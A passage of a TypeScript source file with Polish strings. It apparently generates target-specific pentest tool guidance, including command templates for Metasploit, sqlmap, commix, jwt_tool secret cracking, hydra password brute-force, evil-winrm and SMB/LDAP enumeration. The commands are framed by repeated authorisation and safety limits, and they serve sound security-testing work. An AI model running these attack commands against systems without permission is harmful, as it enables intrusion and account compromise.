    "Nietypowe 200/403 (backupy, .git, .env, panele, API), 301 do katalogu, rozmiar odpowiedzi inny niż w odpowiedzi bazowej. 403 też może oznaczać istniejący zasób — potwierdź w Repeaterze; porównaj z sekcją ekspozycji.",
    "ffuf-*.json + potwierdzenie GET w Repeaterze (status, nagłówki, zredagowany fragment).",
    "Używaj małego rate (-rate/--max-rate) i tylko w RoE; bez fuzzowania bez limitu. Nie pobieraj baz/danych po znalezieniu.",
  );
  tool(
    "nikto",
    "skan znanych błędnych konfiguracji web, starych plików/CGI i brakujących nagłówków (wolny i głośny).",
    `szybki przegląd typowych braków dla ${origin} (nagłówki bezpieczeństwa, stare pliki, domyślne instalacje) przed ręcznym testem w Burpie.`,
    `nikto -h ${origin}/ -Tuning 1 -maxtime 300${isHttps ? " -ssl" : ""} -o nikto-${host}.txt -Format txt`,
    "Linie '+ /ścieszka' to znalezione pliki/nagłówki, a 'OSVDB/CVE' to znane problemy — nikto ma false positives, każdą pozycję potwierdź w Repeaterze/curl. -Tuning 1 ogranicza do ciekawych plików/konfiguracji.",
    "nikto-*.txt + potwierdzenie trafień w Burp Repeaterze.",
    "Skan wolny i głośny — niski priorytet, poza godzinami szczytu, tylko w RoE.",
  );
  tool(
    "nuclei",
    "silnik szablonów detekcji: CVE, ekspozycje, błędne konfiguracje, domyślne dane, panele (większość szablonów nieinwazyjna).",
    cveIds.length
      ? `potwierdza konkretne CVE z tej sesji (${cveIds.slice(0, 4).join(", ")}) oraz ogólne ekspozycje/misconfig na ${origin} szablonami dopasowanymi do technologii.`
      : `sprawdza znane ekspozycje i błędne konfiguracje na ${origin} (brak CVE w sesji — użyj tagów exposure/misconfig).`,
    cveIds.length
      ? `nuclei -u ${origin}/ -id ${cveIds.slice(0, 4).map(x => x.toLowerCase()).join(",")} -severity critical,high -rl 10 -o nuclei-cve-${host}.txt\nnuclei -u ${origin}/ -tags cve,exposure,misconfig -severity critical,high,medium -rl 20 -o nuclei-${host}.txt`
      : `nuclei -u ${origin}/ -tags exposure,misconfig,panel -severity critical,high,medium -rl 20 -o nuclei-${host}.txt`,
    "[id] [matched] URL oznacza trafienie szablonu — potwierdź ręcznie w Repeaterze lub przez check. 'no templates provided' oznacza brak szablonu w lokalnej wersji (uruchom nuclei -update-templates); sprawdź: find ~/.local/nuclei-templates -iname '*[CVE-ID]*'.",
    "nuclei-*.txt + żądanie/odpowiedź z Repeatera potwierdzające trafienie.",
    "Ustaw -rl (rate limit), unikaj szablonów destrukcyjnych/DoS; tylko w RoE.",
  );
  tool(
    "testssl.sh / sslscan",
    "pełny audyt TLS: protokoły, szyfry, podatności (Heartbleed, ROBOT, Sweet32 itp.), certyfikat, HSTS/OCSP.",
    `weryfikuje stan TLS z karty (cert: ${f.tlsLatest?.issuer || "?"}${f.tlsLatest?.notAfter ? `, ważny do ${f.tlsLatest.notAfter.slice(0, 10)}` : ""}${f.certExpired ? `, wygasłych w CT: ${f.certExpired}` : ""}) na żywo dla ${host}:443.`,
    `testssl.sh --full --color 0 ${host}:443 > testssl-${host}.txt\nsslscan --show-certificate ${host}:443`,
    "Szukaj 'SSLv2/SSLv3/TLS 1.0 offered', 'VULNERABLE', 'certificate expired', słabych szyfrów (RC4/3DES/CBC) i niezgodności SAN z hostem. Porównaj certyfikat z CT (daty, SAN, wystawca).",
    "testssl-*.txt / output sslscan + SAN i daty certyfikatu (openssl x509).",
    "Połączenia TLS są lekkie, ale pełny testssl wysyła wiele prób — tylko w RoE, najlepiej poza godzinami szczytu.",
  );
  tool(
    "openssl",
    "ręczny odczyt certyfikatu (subject, issuer, daty, SAN), protokołu i szyfru połączenia TLS.",
    `niezależna weryfikacja certyfikatu i SNI dla ${host} — przydatna przy wygasłych certyfikatach, niezgodności SAN lub hostach wirtualnych (vhost).`,
    `echo | openssl s_client -connect ${host}:443 -servername ${host} 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName\nopenssl s_client -connect ${host}:443 -servername ${host} </dev/null 2>/dev/null | grep -E "Protocol|Cipher|Verify return code"`,
    "Verify return code: 0 = łańcuch zaufany; SAN musi zawierać testowany host (inaczej błąd nazwy); daty pokazują ważność; Protocol/Cipher pokazują negocjowany standard. Niezgodność = finding konfiguracyjny.",
    "output x509 + porównanie z rekordami CT/SAN z karty certyfikatów.",
    "Połączenie TLS jest lekkie; podawaj -servername dla SNI, żeby nie trafić na domyślny vhost.",
  );
  tool(
    "searchsploit (Exploit-DB offline)",
    "lokalna kopia bazy Exploit-DB: wyszukiwanie po produkcie, wersji i CVE, kopiowanie exploita do katalogu roboczego.",
    `błyskawiczne dopasowanie gotowych PoC do wykrytych wersji (${versioned.slice(0, 5).join(", ") || "brak wersji"})${cveIds.length ? ` i CVE (${cveIds.slice(0, 3).join(", ")})` : ""} bez dostępu do internetu.`,
    versioned.length
      ? `searchsploit ${versioned[0]}\nsearchsploit -w ${versioned[0]}\n${cveIds[0] ? `searchsploit ${cveIds[0]}\n` : ""}searchsploit -m [EDB-ID]   # kopiuje exploit do katalogu roboczego`
      : cveIds.length
        ? `searchsploit ${cveIds[0]}\nsearchsploit -w ${cveIds[0]}\nsearchsploit -m [EDB-ID]   # kopiuje exploit do katalogu roboczego`
        : `searchsploit -u   # aktualizacja bazy\nsearchsploit [produkt] [wersja]\nsearchsploit -m [EDB-ID]`,
    "Kolumny Title | Path (plik .txt/.rb/.py). 'Exploit Title' dopasowany do wersji = trop; otwórz plik i sprawdź warunki (uwierzytelnienie, endpoint, parametr). -w dodaje linki do www; -m kopiuje exploit lokalnie.",
    "wynik searchsploit + kopia exploita (jeśli jest) z numerem EDB-ID; bez uruchamiania na produkcji.",
    "Uruchamiaj PoC tylko w labie/kopii; na produkcji najpierw check/1:1 w Repeaterze, w RoE.",
  );
  tool(
    "msfconsole (Metasploit)",
    "framework exploitów i modułów auxiliary: wyszukiwanie modułów, konfiguracja, nieinwazyjny check, eksploatacja w labie.",
    cveIds.length
      ? `dopasowuje moduł do CVE z sesji (${cveIds.slice(0, 3).join(", ")}); 'check' pozwala potwierdzić podatność bez pełnej eksploatacji.`
      : `wyszukiwanie modułów dla wykrytego stacku (${versioned.slice(0, 3).join(", ") || "brak wersji"}) i usług z otwartych portów.`,
    cveIds.length
      ? `msfconsole -q\nsearch cve:${cveNumber(cveIds[0])}\nuse [moduł-z-sekcji-Podatności]\nset RHOSTS ${host}\nshow options\ncheck\n# run dopiero po check = vulnerable, na kopii/labie i w RoE`
      : `msfconsole -q\nsearch ${(versioned[0] || f.serverHeader || "apache").toLowerCase().split(/[^a-z0-9]+/)[0] || "apache"}\nuse [moduł]\nset RHOSTS ${host}\nshow options\ncheck`,
    "'check' zwraca 'The target is vulnerable/not exploitable' (nie wszystkie moduły obsługują check); auxiliary uruchamiasz przez 'run'. Brak modułu lokalnie = git pull w frameworku i reload_all. Pełny exploit zmienia stan — tylko lab/kopia.",
    "output check + żądania z Burpa (jeśli ruch przez proxy) i banner potwierdzający wersję.",
    "check/run tylko w RoE; pełny exploit najpierw na labie/stagingu; przy eksploatacji przez proxy ustaw PROXIES w module.",
  );
  tool(
    "waybackurls / gau",
    "pobiera historyczne URL-e z Internet Archive (waybackurls) i Common Crawl/URLScan (gau) wraz z parametrami.",
    `sesja ma ${f.waybackUrls?.length || 0} historycznych URL-i; narzędzia uzupełniają listę i znajdują zapomniane panele, backupy i parametry dla ${base}.`,
    `waybackurls ${base} | tee wayback-${base}.txt\ngau ${base} --threads 2 | tee gau-${base}.txt\ncat wayback-${base}.txt gau-${base}.txt | sort -u | httpx -silent -status-code -mc 200,401,403`,
    "Stare ścieżki i parametry; sprawdź żywotność przez httpx/curl. Parametry z historycznych URL-i testuj w Burpie (XSS/SQLi/SSRF według PoC) — często dotyczą starych, nieaktualnych endpointów.",
    "lista żywych historycznych URL-i + odpowiedź z Repeatera dla znalezionych ścieżek.",
    "Pobieranie historii jest pasywne; aktywne httpx/curl na żywych ścieżkach tylko w RoE.",
  );
  tool(
    "interactsh-client",
    "serwer i klient OOB (out-of-band) do wykrywania blind SSRF, XXE, RCE i wycieków DNS/HTTP — odpowiednik Burp Collaboratora.",
    `potwierdza, czy serwer wykonuje żądania do podanego URL/webhooka (${f.pageInfo?.params?.length || 0} parametrów i ${f.pageInfo?.endpoints?.length || 0} endpointów do sprawdzenia) — bez widocznej odpowiedzi w HTTP.`,
    `interactsh-client -v -o interactsh-${host}.log\n# wklej wygenerowany adres [unikalny].oast.pro w pole URL / XML / nagłówek w Burp Repeaterze`,
    "Callback DNS/HTTP z unikalnym identyfikatorem = serwer wykonał żądanie. Zapisz czas, źródło (parametr/endpoint) i pełny adres. Brak callbacku nie zawsze wyklucza SSRF (np. egress filtrowany).",
    "log interactsh-*.log z callbackiem + żądanie z Repeatera zawierające adres OOB.",
    "Używaj wyłącznie do potwierdzenia własnych testów w RoE; nie kieruj serwera na cudze usługi.",
  );
  tool(
    "wafw00f",
    "wykrywa WAF i jego producenta na podstawie fingerprintu odpowiedzi i strony blokady.",
    `sesja wskazuje WAF: ${f.waf || "brak w danych pasywnych"}${f.edgeProvider ? ` · CDN/edge: ${f.edgeProvider}` : ""}; wafw00f potwierdza i pomaga dobrać tempo testów oraz szukać bezpośredniego originu.`,
    `wafw00f -a ${origin}/ -o wafw00f-${host}.txt`,
    "'is behind [nazwa] WAF' = potwierdzony WAF; 'No WAF detected' = brak sygnału (może być ukryty). WAF nie oznacza braku podatności — testuj też origin (jeśli w zakresie) i porównuj odpowiedzi.",
    "output wafw00f + porównanie nagłówków/odpowiedzi z CDN i bezpośredniego IP (w RoE).",
    "Lekkie sondy, ale mogą być logowane — tylko w RoE; nie próbuj obejścia WAF poza zakresem.",
  );
  tool(
    "tcpdump",
    "podgląd i zapis własnego ruchu testowego (handshake, żądania, callbacki OOB) do pliku pcap.",
    `niezależny dowód sieciowy dla testów na ${f.ip || host}: pokazuje, czy żądania z Twoich narzędzi (curl/msf/Burp) faktycznie dotarły i co odpowiedział serwer.`,
    `sudo tcpdump -i any -nn -s0 -w capture-${host}.pcap "host ${f.ip || host}"`,
    "Otwórz pcap w Wireshark; filtruj http/dns/tls; porównaj czas żądań z logami narzędzi. Przydatne przy blind OOB (czy przyszedł DNS/HTTP) i przy weryfikacji ruchu przez proxy.",
    "plik pcap-*.pcap + opis przepływu (request/response) powiązany z komendą i czasem.",
    "Zapisuj wyłącznie własny ruch testowy; nie podsłuchuj innych użytkowników ani sieci poza zakresem.",
  );

  // --- NARZĘDZIA WARUNKOWE ---
  if (f.pageInfo?.endpoints?.length || f.pageInfo?.params?.length || f.pageInfo?.forms || f.pageInfo?.subpages?.length) {
    tool(
      "sqlmap",
      "automatyczna detekcja i weryfikacja SQL injection (boolean/time/error/UNION), rozpoznanie DBMS i enumeracja — z kontrolą poziomu i ryzyka.",
      `wykryto ${f.pageInfo?.params?.length || 0} parametrów i ${f.pageInfo?.forms || 0} formularzy (w tym ${f.pageInfo?.passwordForms || 0} z hasłem) — sprawdź tylko konkretny parametr skopiowany z Burpa, nie całą aplikację.`,
      `sqlmap -u "${origin}/?[parametr]=test" --batch --level=1 --risk=1 --random-agent\nsqlmap -r request.txt --batch --level=1 --risk=1 --dbms=[typ]   # request.txt = żądanie skopiowane z Burp Repeatera`,
      "Komunikaty 'parameter is vulnerable' + typ wstrzyknięcia i DBMS. 'all tested parameters do not appear injectable' przy level/risk=1 nie wyklucza SQLi (spróbuj większego level tylko w labie). Nie używaj --dump na produkcji — dowodem ma być wersja/DBMS, nie dane.",
      "output sqlmap + żądanie/odpowiedź z Repeatera pokazujące różnicę (błąd SQL/boolean/time) + potwierdzenie DBMS.",
      "Tylko parametr z PoC/Burpa, --level=1 --risk=1, nigdy --risk=3/--level=5 na produkcji; bez dumpowania danych; staging/kopia, w RoE.",
    );
    tool(
      "dalfox",
      "skaner XSS (reflected/stored/DOM) z weryfikacją payloadu i obsługą parametrów z pliku URL-i.",
      `sprawdza parametr/URL z sesji (${f.pageInfo?.params?.slice(0, 6).join(", ") || "parametry z JS/formularzy"}) pod kątem odbicia i wykonania payloadu — tylko pojedyncze, wybrane parametry.`,
      `dalfox url "${origin}/?[parametr]=test" --skip-bav --silence\ndalfox file urls-z-burpa.txt --skip-bav --delay 300`,
      "Linie [V] = zweryfikowany XSS z payloadem; [R] = reflected (trop); false positives potwierdź w przeglądarce/Repeaterze (kontekst HTML/JS/atrybut). Zapisuj payload i miejsce odbicia.",
      "payload + żądanie i odpowiedź z Repeatera oraz dowód wykonania markera (alert/console) w przeglądarce testowej.",
      "Aktywne payloady — tylko parametr z Burpa, mały delay, w RoE; nie skanuj całej domeny bez zgody.",
    );
    tool(
      "commix",
      "automatyczna detekcja wstrzyknięć poleceń OS (command injection) w parametrach, formularzach i nagłówkach.",
      `wykryto ${f.pageInfo?.params?.length || 0} parametrów / ${f.pageInfo?.forms || 0} formularzy — commix pomaga potwierdzić wstrzyknięcie poleceń w wybranym polu (np. ping/traceroute/eksport).`,
      `commix --url="${origin}/?[parametr]=test" --batch --level=1 --risk=1`,
      "'is vulnerable to OS command injection' + typ (results-based/blind/time-based) i system. Blind potwierdzaj callbackiem interactsh/Collaborator. Nie wykonuj destrukcyjnych poleceń — dowodem jest np. id/whoami w labie.",
      "output commix + żądanie/odpowiedź z Burpa oraz wynik bezpiecznego polecenia (id) w labie/kopii.",
      "Tylko staging/kopia w RoE; --level=1 --risk=1; bez poleceń zmieniających stan i bez DoS.",
    );
    tool(
      "arjun / paramspider",
      "odkrywanie ukrytych parametrów GET/POST (arjun) oraz parametrów z historycznych URL-i (paramspider).",
      `uzupełnia listę parametrów (${f.pageInfo?.params?.length || 0}) o ukryte wejścia, które mogą być pominięte w JS/HTML i prowadzić do IDOR, SSRF lub wstrzyknięć.`,
      `arjun -u ${origin}/ --get -m GET,POST -o arjun-${host}.txt\nparamspider -d ${base}`,
      "Lista znalezionych parametrów i ich zachowanie (rozmiar odpowiedzi/status). Nowe parametry dodaj do testów w Repeaterze/Intruderze z małą listą; sprawdź, czy zmieniają logikę lub ujawniają dane.",
      "arjun-*.txt + żądanie/odpowiedź z Repeatera dla znalezionego parametru.",
      "Aktywne żądania — mała lista, kontrolowane tempo, tylko w RoE.",
    );
  }
  const isWp = !!f.wpChecks?.length || has(/wordpress|woocommerce/);
  if (isWp) {
    tool(
      "WPScan",
      "skaner WordPress: wersje rdzenia, wtyczek i motywów, podatne komponenty (CVE), użytkownicy, konfiguracja.",
      `sesja wykryła WordPress${f.wpChecks?.length ? ` (${f.wpChecks.length} komponentów, nieaktualne: ${f.wpChecks.filter(c => c.outdated).length})` : ""} na ${origin} — WPScan dopasowuje CVE do dokładnych wersji.`,
      `wpscan --url ${origin}/ --enumerate vp,vt,u --plugins-detection mixed --api-token [TOKEN] -o wpscan-${host}.txt\nwpscan --url ${origin}/ --enumerate p --plugins-detection aggressive --request-timeout 20`,
      "Sekcje [i] Plugin/Theme z wersją i [!!] CVE — potwierdź wersję plikiem (readme.txt) i PoC; sekcja Users pokazuje enumerację kont. 'Aggressive' jest głośne — używaj tylko w RoE.",
      "raport WPScan + wersja komponentu z pliku/nagłówka + CVE/PoC i żądanie z Repeatera.",
      "Używaj tokena API i limitu tempa; plugins-detection aggressive i enumeracja użytkowników tylko w RoE; bez brute-force haseł.",
    );
  }
  if (has(/drupal|joomla|magento|prestashop/)) {
    const cms = /drupal/.test(stack) ? "drupal" : /joomla/.test(stack) ? "joomla" : /magento/.test(stack) ? "magento" : "prestashop";
    tool(
      "droopescan",
      `skaner CMS (${cms}): wersje rdzenia, wtyczek/motywów, podatne komponenty i użytkownicy.`,
      `sesja wskazuje ${cms} na ${origin} — dopasuj wersje komponentów do CVE i sprawdź domyślne ścieżki administracyjne.`,
      `droopescan scan ${cms} -u ${origin}/ -o droopescan-${host}.txt`,
      "Wykryte wersje i potencjalnie podatne komponenty; potwierdź wersję plikiem (CHANGELOG/readme) i sprawdź CVE w NVD/Exploit-DB.",
      "output droopescan + potwierdzenie wersji i żądanie z Repeatera.",
      "Skan aktywne — kontrolowane tempo, tylko w RoE.",
    );
  }
  if (has(/graphql/) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) {
    tool(
      "InQL / graphql-cop",
      "analiza GraphQL: introspekcja schematu, mutacje, pola ukryte, sugestie pól, brak autoryzacji per pole (InQL to BApp, graphql-cop to CLI).",
      `endpoint GraphQL jest sygnalizowany w technologiach/endpointach (${(f.pageInfo?.endpoints || []).filter(e => /graphql/i.test(e)).slice(0, 3).join(", ") || "GraphQL"}) — sprawdź schemat i autoryzację.`,
      `graphql-cop -t ${origin}/graphql\n# Burp: Extender → BApp Store → InQL → wskaż endpoint GraphQL → Analyze`,
      "graphql-cop wypisuje findings (introspection enabled, field suggestions, batching, mutacje bez uwierzytelnienia). InQL pokazuje pełny schemat — oznacz mutacje i pola zwracające dane innych użytkowników.",
      "zrzut schematu + odpowiedź z danymi obiektu innego konta testowego (sesja A vs B).",
      "Najpierw introspekcja/odczyt; mutacje zmieniające stan tylko w RoE i na kontach testowych.",
    );
  }
  if (f.htmlSecrets?.some(s => /eyJ|jwt/i.test(s)) || /jwt|oauth/.test(stack) || (f.pageInfo?.endpoints || []).some(e => /jwt|oauth|token|auth/i.test(e))) {
    tool(
      "jwt_tool",
      "test tokenów JWT: dekodowanie, alg=none, słaby sekret (HS256), mylenie algorytmów, modyfikacja claims i test akceptacji.",
      `w sesji są sygnały tokenów/JWT/OAuth (${f.htmlSecrets?.length || 0} podejrzanych wartości w HTML) — sprawdź, czy da się zmienić rolę/użytkownika lub obejść podpis.`,
      `jwt_tool [JWT] -T\njwt_tool [JWT] -M at -t "${origin}/[endpoint]" -rh "Authorization: Bearer [JWT]"\njwt_tool [JWT] -C -d /usr/share/wordlists/rockyou.txt   # łamanie sekretu tylko z pisemną zgodą i w RoE`,
      "jwt_tool pokazuje claims i wyniki testów (np. alg=none accepted, weak secret). Zaakceptowany zmodyfikowany token = krytyczne obejście autoryzacji. Nie używaj prawdziwych sekretów z produkcji w testach.",
      "oryginalny i zmodyfikowany JWT + odpowiedź endpointu akceptująca zmieniony token (dostęp do danych/roli).",
      "Łamanie sekretu (słownik) tylko z pisemną zgodą w RoE; na produkcji testuj wyłącznie konta testowe.",
    );
  }
  if (f.htmlSecrets?.length || f.pageInfo?.sourceMaps?.length || f.pageInfo?.jsFiles?.length) {
    tool(
      "gitleaks / trufflehog",
      "wykrywanie sekretów (klucze API, tokeny, hasła) w pobranych plikach JS, source mapach i repozytoriach.",
      `sesja ma ${f.htmlSecrets?.length || 0} podejrzanych wartości w HTML${f.pageInfo?.sourceMaps?.length ? ` i ${f.pageInfo.sourceMaps.length} source map` : ""}${f.pageInfo?.jsFiles?.length ? `, ${f.pageInfo.jsFiles.length} plików JS` : ""} — zweryfikuj, które są prawdziwe i aktywne.`,
      `mkdir -p app-js && cd app-js   # pobierz pliki JS/source mapy przez Burp HTTP history (Save response body)\ngitleaks detect --source . --redact -v\ntrufflehog filesystem . --only-verified`,
      "Trafienia: plik, linia, typ sekretu (zredagowany). 'verified' = klucz aktywny (trufflehog) — wtedy natychmiast rotuj. Fałszywe pozycje (przykłady, placeholdery) odrzuć po ręcznej analizie.",
      "zredagowany fragment sekretu + plik/URL + ocena aktywności (bez użycia klucza) + rekomendacja rotacji.",
      "Nie używaj cudzych sekretów do testów; nie publikuj pełnych wartości w raporcie; rotacja przed dalszymi testami.",
    );
  }
  if (f.pageInfo?.jsLibraries?.length || (f.pageInfo?.assets || []).some(a => /\.js(\?|$)/i.test(a))) {
    tool(
      "retire.js",
      "wykrywa przestarzałe biblioteki JavaScript i dopasowuje znane CVE (jQuery, Bootstrap, Angular, Lodash itp.).",
      `wykryto biblioteki JS${f.pageInfo?.jsLibraries?.length ? ` (${f.pageInfo.jsLibraries.slice(0, 6).join(", ")})` : ""} — sprawdź, czy wersje są podatne i czy odpowiadają faktycznie ładowanym plikom.`,
      `retire --jspath ./app-js --outputformat json --outputpath retire-${host}.json`,
      "Lista bibliotek z wersją, CVE i severity. Stara wersja ≠ automatyczna eksploatacja — trzeba potwierdzić, że plik jest ładowany i osiągalny, a PoC pasuje do kontekstu.",
      "raport retire (JSON) + potwierdzenie wersji w pliku i żądanie/odpowiedź dla PoC.",
      "Pobieranie plików przez Burpa w RoE; exploit biblioteki testuj w labie/kopii.",
    );
  }
  if (hasPort(22)) {
    tool(
      "ssh-audit",
      "audyt konfiguracji SSH: algorytmy kex/szyfry/MAC, klucze hosta, znane słabości i rekomendacje.",
      `port 22 jest otwarty${f.portDetails?.some(p => p.port === 22 && p.product) ? ` (${f.portDetails.find(p => p.port === 22)?.product})` : ""} — sprawdź, czy nie ma przestarzałych algorytmów i czy wymagane jest MFA/klucz.`,
      `ssh-audit ${host}\nssh-audit -j ${host} > ssh-audit-${host}.json`,
      "Sekcje (banner), (kex), (key), (enc), (mac) z oznaczeniami (warn)/(fail) — algorytmy oznaczone na czerwono są przestarzałe. Nie wykonuj prób logowania haseł.",
      "output ssh-audit + banner SSH (nmap -sV) + informacja, czy widoczne są ograniczenia uwierzytelniania.",
      "Bez brute-force i credential stuffingu (logowania wykradzionymi danymi); test logowania tylko kontami testowymi w RoE.",
    );
  }
  if (hasPort(445, 139)) {
    tool(
      "smbclient / enum4linux-ng / netexec",
      "enumeracja SMB: udziały, użytkownicy, grupy, domeny, tryb podpisywania i informacje o systemie (często anonimowo).",
      `porty SMB (${ports.filter(p => [139, 445].includes(p)).join(", ")}) są otwarte — sprawdź, czy anonimowy dostęp ujawnia udziały lub konta.`,
      `smbclient -L //${host} -N\nenum4linux-ng -A ${host} -oJ enum4linux-${host}.json\nnetexec smb ${host} -u '' -p '' --shares --signing`,
      "Lista udziałów bez hasła = krytyczna ekspozycja; enum4linux pokazuje użytkowników/grupy/politykę haseł; 'signing: False' = podatność na relay (kontekst). Nie pobieraj plików z udziałów — dowodem jest listing.",
      "listing udziałów/użytkowników bez uwierzytelnienia + zrzut wyniku z datą.",
      "Tylko dostęp anonimowy i odczyt; bez brute-force haseł i bez zapisu do udziałów. Tylko w RoE, najlepiej w labie lub odosobnionej sieci (testy relay przeprowadź osobno, poza tym krokiem).",
    );
  }
  if (hasPort(389, 636, 3268, 3269)) {
    tool(
      "ldapsearch",
      "zapytania LDAP/AD: rootDSE, naming contexts, schemat, wpisy anonimowe (użytkownicy/grupy, jeśli pozwala konfiguracja).",
      `porty LDAP (${ports.filter(p => [389, 636, 3268, 3269].includes(p)).join(", ")}) są otwarte — sprawdź anonymous bind i wyciek informacji o katalogu.`,
      `ldapsearch -x -H ldap://${host}:389 -s base namingContexts\nldapsearch -x -H ldap://${host}:389 -s base '(objectClass=*)' defaultNamingContext\nldapsearch -x -H ldaps://${host}:636 -s base`,
      "namingContexts/defaultNamingContext = struktura domeny; jeśli zwraca wpisy bez bindowania — anonimowy odczyt. Nie rób pełnego dumpa katalogu; dowodem jest rootDSE i kilka przykładowych wpisów.",
      "output rootDSE + zrzut potwierdzający anonymous bind (bez masowego eksportu danych).",
      "Wyłącznie odczyt/anonimowy bind; bez łamania haseł i bez zapisów w katalogu; w RoE.",
    );
  }
  if (hasPort(5985, 5986)) {
    tool(
      "evil-winrm / curl (WinRM)",
      "WinRM (5985 HTTP / 5986 HTTPS): sprawdzenie dostępności endpointu /wsman i interaktywne logowanie kontami testowymi (evil-winrm).",
      `porty WinRM (${ports.filter(p => [5985, 5986].includes(p)).join(", ")}) są otwarte — potwierdź, że usługa wymaga uwierzytelnienia i nie jest wystawiona publicznie bez MFA/VPN.`,
      `curl -sk -I http://${host}:5985/wsman\ncurl -sk -I https://${host}:5986/wsman\nevil-winrm -i ${host} -u [user] -p [pass]   # tylko konta testowe w RoE`,
      "401/403 = usługa wymaga uwierzytelnienia (dobrze); 200 na /wsman bez uwierzytelnienia = krytyczna ekspozycja. evil-winrm łączy się dopiero z poprawnymi danymi testowymi — nie używaj prawdziwych kont produkcyjnych.",
      "nagłówki odpowiedzi /wsman (status) + ewentualne logowanie kontem testowym z datą i poleceniem whoami w RoE.",
      "Tylko konta testowe i pisemna zgoda; bez brute-force i credential stuffingu (wykorzystania wykradzionych danych logowania).",
    );
  }
  if (hasPort(21, 22, 23, 25, 110, 143, 3389, 5900) || f.openAdminPanels?.length) {
    tool(
      "hydra (TYLKO z pisemną zgodą RoE)",
      "testowanie siły haseł / credential stuffing na usługach sieciowych i formularzach logowania — narzędzie głośne i ryzykowne.",
      `wykryto ${f.openAdminPanels?.length ? `${f.openAdminPanels.length} publicznych paneli` : "usługi logowania"}${ports.length ? ` i porty ${ports.filter(p => [21, 22, 23, 25, 110, 143, 3389, 5900].includes(p)).join(", ")}` : ""} — zamiast brute-force najpierw sprawdź politykę blokady konta, MFA i ewentualne domyślne dane na koncie testowym.`,
      `hydra -L users-test.txt -P pass-test.txt -f -t 4 ssh://${host}\nhydra -l admin -P pass-test.txt -f -t 2 ${origin} http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"`,
      "'login: ... password: ...' = znalezione dane logowania (testowe). Przy blokadzie konta przerwij. Hydra nie omija MFA — wynik bez MFA na koncie uprzywilejowanym = krytyczny finding.",
      "wynik hydry tylko dla konta testowego + zrzut potwierdzający brak MFA/limitów; lista prób i czas.",
      "⚠️ WYŁĄCZNIE z pisemną zgodą, na kontach testowych, z małą liczbą prób (-t 1-4, -f); bez brute-force na produkcji i bez blokowania kont użytkowników. Preferuj ręczne sprawdzenie kilku domyślnych par.",
    );
  }
  if (f.hostname || f.baseDomain) {
    tool(
      "dnsrecon",
      "rekonesans DNS: rekordy standardowe, SRV, zone transfer, słownikowe wyliczanie subdomen (brt), zapis do CSV/JSON.",
      `uzupełnia rekonesans DNS dla ${base} (NS: ${f.nameservers?.slice(0, 3).join(", ") || "?"}, MX: ${f.mxRecords?.length || 0}, SRV: ${f.srvRecords?.length || 0}) i sprawdza AXFR na autorytatywnych serwerach.`,
      `dnsrecon -d ${base} -t std -c dnsrecon-${base}.csv\ndnsrecon -d ${base} -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --threads 5 -c dnsrecon-brt-${base}.csv`,
      "Rekordy standardowe/SRV oraz wyniki brt (nowe subdomeny). 'Zone Transfer' w wyniku = otwarty AXFR. Nowe nazwy zweryfikuj httpx i dodaj do Scope tylko w RoE.",
      "dnsrecon-*.csv + potwierdzenie żywotności znalezionych hostów.",
      "-t std jest lekkie; -t brt/AXFR aktywne — mały limit wątków, tylko w RoE.",
    );
  }
  if (ports.length) {
    tool(
      "naabu / masscan",
      "szybkie skanowanie portów TCP (naabu) oraz skanowanie masowe z wysokim rate (masscan — bardzo głośny).",
      `dane pasywne wskazują ${ports.length} portów (${ports.slice(0, 20).join(", ")}${ports.length > 20 ? " …" : ""}); naabu zweryfikuje je na żywo i może ujawnić dodatkowe usługi.`,
      `naabu -host ${host} -top-ports 1000 -rate 100 -o naabu-${host}.txt\n# masscan tylko z pisemną zgodą i w RoE: sudo masscan ${f.ip || host} -p1-65535 --rate 500 --wait 2 -oL masscan-${host}.txt`,
      "Lista otwartych portów; porównaj z danymi pasywnymi (Shodan) — rozbieżności mogą oznaczać firewall/CDN lub zmianę usług. Dla nowych portów uruchom nmap -sV.",
      "naabu-*.txt + nmap -sV dla nowych portów.",
      "masscan potrafi zalać sieć i routery — domyślnie używaj naabu z małym -rate; masscan tylko w RoE, poza godzinami szczytu i z uzgodnionym limitem.",
    );
  }
  {
    const dbCmds: string[] = [];
    const dbDesc: string[] = [];
    const addDb = (port: number, label: string, cmds: string[]) => {
      if (!hasPort(port)) return;
      dbDesc.push(`${label} (${port})`);
      dbCmds.push(...cmds);
    };
    addDb(3306, "MySQL/MariaDB", [`nmap -sV -Pn -p 3306 --script mysql-info ${host}`, `mysql -h ${host} -P 3306 -u [user] -p --ssl-mode=REQUIRED`]);
    addDb(5432, "PostgreSQL", [`nmap -sV -Pn -p 5432 ${host}`, `psql "host=${host} port=5432 dbname=postgres user=[user] sslmode=require"`]);
    addDb(6379, "Redis", [`redis-cli -h ${host} -p 6379 PING`, `redis-cli -h ${host} -p 6379 INFO server`, `nmap -sV -Pn -p 6379 --script redis-info ${host}`]);
    addDb(27017, "MongoDB", [`mongosh "mongodb://${host}:27017/" --eval 'db.runCommand({ping:1})'`, `nmap -sV -Pn -p 27017 ${host}`]);
    addDb(9200, "Elasticsearch", [`curl -sk http://${host}:9200/`, `curl -sk http://${host}:9200/_cluster/health`]);
    addDb(1433, "MSSQL", [`nmap -sV -Pn -p 1433 --script ms-sql-info ${host}`]);
    addDb(1521, "Oracle", [`nmap -sV -Pn -p 1521 --script oracle-tns-version ${host}`]);
    addDb(5984, "CouchDB", [`curl -s http://${host}:5984/`, `curl -s http://${host}:5984/_all_dbs`]);
    addDb(9042, "Cassandra", [`nmap -sV -Pn -p 9042 ${host}`]);
    addDb(8086, "InfluxDB", [`curl -s http://${host}:8086/ping`, `curl -s http://${host}:8086/health`]);
    addDb(7474, "Neo4j", [`curl -sk https://${host}:7474/`, `curl -sk http://${host}:7474/`]);
    addDb(11211, "Memcached", [`nmap -sV -Pn -p 11211 ${host}`, `echo stats | nc -w 2 ${host} 11211`]);
    addDb(2181, "ZooKeeper", [`echo ruok | nc -w 2 ${host} 2181`, `nmap -sV -Pn -p 2181 --script zookeeper-info ${host}`]);
    if (dbCmds.length) {
      tool(
        "klienty baz danych i cache",
        "bezpieczne sprawdzenie wersji, wymogu uwierzytelnienia i podstawowych metadanych usług bazodanowych/cache.",
        `otwarte porty: ${dbDesc.join(", ")} — najpierw ustal wersję i czy usługa wymaga hasła; anonimowy dostęp = krytyczna ekspozycja.`,
        dbCmds.join("\n"),
